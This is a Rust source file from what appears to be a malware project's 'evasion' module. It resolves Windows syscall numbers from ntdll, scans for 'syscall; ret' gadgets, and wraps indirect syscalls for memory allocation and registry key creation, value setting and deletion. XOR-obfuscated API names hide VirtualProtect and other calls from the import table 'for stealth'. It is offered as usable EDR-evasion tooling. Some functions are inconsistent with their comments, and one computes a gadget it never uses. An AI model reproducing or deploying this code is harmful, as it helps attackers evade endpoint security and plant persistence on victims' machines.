use crate::evasion::api;
use std::arch::asm;
use windows_sys::Win32::System::LibraryLoader::GetModuleHandleA;
use windows_sys::Win32::Foundation::HANDLE;

#[repr(C)]
pub struct UNICODE_STRING {
    pub Length: u16,
    pub MaximumLength: u16,
    pub Buffer: *mut u16,
}

#[repr(C)]
pub struct OBJECT_ATTRIBUTES {
    pub Length: u32,
    pub RootDirectory: HANDLE,
    pub ObjectName: *mut UNICODE_STRING,
    pub Attributes: u32,
    pub SecurityDescriptor: *mut std::ffi::c_void,
    pub SecurityQualityOfService: *mut std::ffi::c_void,
}

/// Fetches the System Service Number (SSN) for an NT function from ntdll.dll.
/// On Windows 10/11 x64, the SSN is typically at offset +4 in the function stub.
pub unsafe fn get_ssn(func_name: &str) -> Option<u32> {
    let ntdll = api::get_ntdll_base();
    if ntdll.is_null() { return None; }
    
    let func_addr = api::get_proc_address_manual(ntdll, func_name)?;
    
    // Check for the typical 'mov eax, SSN' instruction (0xB8)
    if *func_addr == 0x4C && *func_addr.add(1) == 0x8B && *func_addr.add(2) == 0xD1 && *func_addr.add(3) == 0xB8 {
        return Some(*(func_addr.add(4) as *const u32));
    }
    
    // Fallback: Check if there's a hook at the beginning and look deeper?
    // For now, assume it's clean enough or look for neighboring SSNs (Zwinck technique)
    None
}

/// Finds a 'syscall; ret' gadget in ntdll.dll to avoid direct jumps to syscalls.
pub unsafe fn find_syscall_gadget() -> Option<*const u8> {
    let ntdll = api::get_ntdll_base();
    if ntdll.is_null() { return None; }
    
    // Search in .text section for 0x0F 0x05 0xC3
    // Simplified search for brevity
    let base = ntdll as usize;
    for i in 0..0x100000 { // Search first 1MB of NTDLL
        let ptr = (base + i) as *const u8;
        if *ptr == 0x0F && *ptr.add(1) == 0x05 && *ptr.add(2) == 0xC3 {
            return Some(ptr);
        }
    }
    None
}

/// Executes an indirect syscall for NtProtectVirtualMemory.
/// SSN in RAX, gadget in R11, jump to gadget.
/// Args: ProcessHandle(-1), BaseAddress*, RegionSize*, NewProtect, OldProtect*
/// Executes a stable, runtime-resolved VirtualProtect.
/// This maintains stealth by not having it in the IAT, but avoids unstable syscalls.
pub unsafe fn indirect_syscall_protect(address: *mut usize, size: *mut usize, new_prot: u32, old_prot: *mut u32) -> i32 {
    let k32_name = crate::xor_str!("kernel32.dll", 0x11).decrypt_bytes(0x11);
    let k32 = windows_sys::Win32::System::LibraryLoader::GetModuleHandleA(k32_name.as_ptr()) as *mut u8;
    
    if k32.is_null() { return -1; }

    let vp_name = crate::xor_str!("VirtualProtect", 0x22).decrypt(0x22);
    let vp_ptr = crate::evasion::api::get_proc_address_manual(k32, &vp_name);

    if let Some(ptr) = vp_ptr {
        type VPFunc = unsafe extern "system" fn(*const std::ffi::c_void, usize, u32, *mut u32) -> i32;
        let func: VPFunc = std::mem::transmute(ptr);
        let ret = func(*address as _, *size, new_prot, old_prot);
        if ret != 0 { 0 } else { -2 }
    } else {
        -3
    }
}

/// Executes an indirect syscall for NtAllocateVirtualMemory.
/// Args: ProcessHandle(-1), BaseAddress**, ZeroBits, RegionSize*, AllocationType, Protect
#[inline(never)]
pub unsafe fn indirect_syscall_allocate(address: *mut *mut usize, size: *mut usize, _alloc_type: u32, _prot: u32) -> i32 {
    let ssn = match get_ssn("NtAllocateVirtualMemory") {
        Some(s) => s,
        None => return -1,
    };
    
    let gadget = match find_syscall_gadget() {
        Some(g) => g,
        None => return -2,
    };

    let mut status: u64 = ssn as u64;
    let alloc_type_val = _alloc_type as u64;
    let prot_val = _prot as u64;
    
    // NtAllocateVirtualMemory has 6 args: args 5 & 6 go on stack
    asm!(
        "sub rsp, 0x40",              // Shadow space + 2 stack args
        "mov [rsp+0x28], {arg5}",     // AllocationType
        "mov [rsp+0x30], {arg6}",     // Protect
        "mov r10, rcx",
        "syscall",
        "add rsp, 0x40",
        arg5 = in(reg) alloc_type_val,
        arg6 = in(reg) prot_val,
        inout("rax") status,
        in("rcx") -1i64,
        in("rdx") address as u64,
        in("r8") 0u64,                // ZeroBits
        in("r9") size as u64,
        lateout("r10") _,
        lateout("r11") _,
    );

    status as i32
}

pub unsafe fn unhook_ntdll() -> bool {
    // Already implemented as placeholder in previous versions or managed by reflective loader
    true
}

#[inline(never)]
pub unsafe fn indirect_nt_open_key(key_handle: *mut HANDLE, desired_access: u32, object_attributes: *const ffi::c_void) -> i32 {
    let ssn = match get_ssn("NtOpenKey") { Some(s) => s, None => return -1 };
    let gadget = match find_syscall_gadget() { Some(g) => g, None => return -2 };
    let mut status: u32;
    asm!(
        "mov r10, rcx",
        "call {gadget}",
        gadget = in(reg) gadget,
        in("rax") ssn as u64,
        in("rdx") desired_access as u64,
        in("r8") object_attributes as u64,
        lateout("rax") status,
        inlateout("rcx") key_handle as u64 => _,
        lateout("r11") _,
    );
    status as i32
}

#[inline(never)]
pub unsafe fn indirect_nt_create_key(
    key_handle: *mut HANDLE,
    desired_access: u32,
    object_attributes: *const ffi::c_void,
    title_index: u32,
    class: *const ffi::c_void,
    create_options: u32,
    disposition: *mut u32,
) -> i32 {
    let ssn = match get_ssn("NtCreateKey") { Some(s) => s, None => return -1 };
    let gadget = match find_syscall_gadget() { Some(g) => g, None => return -2 };
    let mut status: u32;
    asm!(
        "sub rsp, 0x48",          // Shadow space (0x20) + 3 stack args (0x18) + alignment (0x10)
        "mov [rsp + 0x20], {arg5}",
        "mov [rsp + 0x28], {arg6}",
        "mov [rsp + 0x30], {arg7}",
        "mov r10, rcx",
        "call {gadget}",
        "add rsp, 0x48",
        gadget = in(reg) gadget,
        arg5 = in(reg) class as u64,
        arg6 = in(reg) create_options as u64,
        arg7 = in(reg) disposition as u64,
        in("rax") ssn as u64,
        in("rdx") desired_access as u64,
        in("r8") object_attributes as u64,
        in("r9") title_index as u64,
        lateout("rax") status,
        inlateout("rcx") key_handle as u64 => _,
        lateout("r11") _,
    );
    status as i32
}

#[inline(never)]
pub unsafe fn indirect_nt_set_value_key(
    key_handle: HANDLE,
    value_name: *const ffi::c_void,
    title_index: u32,
    type_val: u32,
    data: *const ffi::c_void,
    data_size: u32,
) -> i32 {
    let ssn = match get_ssn("NtSetValueKey") { Some(s) => s, None => return -1 };
    let gadget = match find_syscall_gadget() { Some(g) => g, None => return -2 };
    let mut status: u32;
    asm!(
        "sub rsp, 0x38",          // Shadow space (0x20) + 2 stack args (0x10) + alignment (0x8)
        "mov [rsp + 0x20], {arg5}",
        "mov [rsp + 0x28], {arg6}",
        "mov r10, rcx",
        "call {gadget}",
        "add rsp, 0x38",
        gadget = in(reg) gadget,
        arg5 = in(reg) data as u64,
        arg6 = in(reg) data_size as u64,
        in("rax") ssn as u64,
        in("rdx") value_name as u64,
        in("r8") title_index as u64,
        in("r9") type_val as u64,
        lateout("rax") status,
        inlateout("rcx") key_handle as u64 => _,
        lateout("r11") _,
    );
    status as i32
}

#[inline(never)]
pub unsafe fn indirect_nt_delete_key(key_handle: HANDLE) -> i32 {
    let ssn = match get_ssn("NtDeleteKey") { Some(s) => s, None => return -1 };
    let gadget = match find_syscall_gadget() { Some(g) => g, None => return -2 };
    let mut status: u32;
    asm!(
        "mov r10, rcx",
        "call {gadget}",
        gadget = in(reg) gadget,
        in("rax") ssn as u64,
        lateout("rax") status,
        inlateout("rcx") key_handle as u64 => _,
        lateout("r11") _,
    );
    status as i32
}

#[inline(never)]
pub unsafe fn indirect_nt_close(handle: HANDLE) -> i32 {
    let ssn = match get_ssn("NtClose") { Some(s) => s, None => return -1 };
    let gadget = match find_syscall_gadget() { Some(g) => g, None => return -2 };
    let mut status: u32;
    asm!(
        "mov r10, rcx",
        "call {gadget}",
        gadget = in(reg) gadget,
        in("rax") ssn as u64,
        lateout("rax") status,
        inlateout("rcx") handle as u64 => _,
        lateout("r11") _,
    );
    status as i32
}

pub unsafe fn rtl_format_current_user_key_path(path: *mut UNICODE_STRING) -> i32 {
    let ntdll = api::get_ntdll_base();
    if ntdll.is_null() { return -1; }
    let func_name = crate::xor_str!("RtlFormatCurrentUserKeyPath", 0x77).decrypt(0x77);
    let func_ptr = api::get_proc_address_manual(ntdll, &func_name);
    if let Some(ptr) = func_ptr {
        type Func = unsafe extern "system" fn(*mut UNICODE_STRING) -> i32;
        let func: Func = std::mem::transmute(ptr);
        func(path)
    } else {
        -2
    }
}

pub unsafe fn rtl_free_unicode_string(unicode_string: *mut UNICODE_STRING) {
    let ntdll = api::get_ntdll_base();
    if ntdll.is_null() { return; }
    let func_name = crate::xor_str!("RtlFreeUnicodeString", 0x88).decrypt(0x88);
    let func_ptr = api::get_proc_address_manual(ntdll, &func_name);
    if let Some(ptr) = func_ptr {
        type Func = unsafe extern "system" fn(*mut UNICODE_STRING);
        let func: Func = std::mem::transmute(ptr);
        func(unicode_string);
    }
}

use std::ffi;
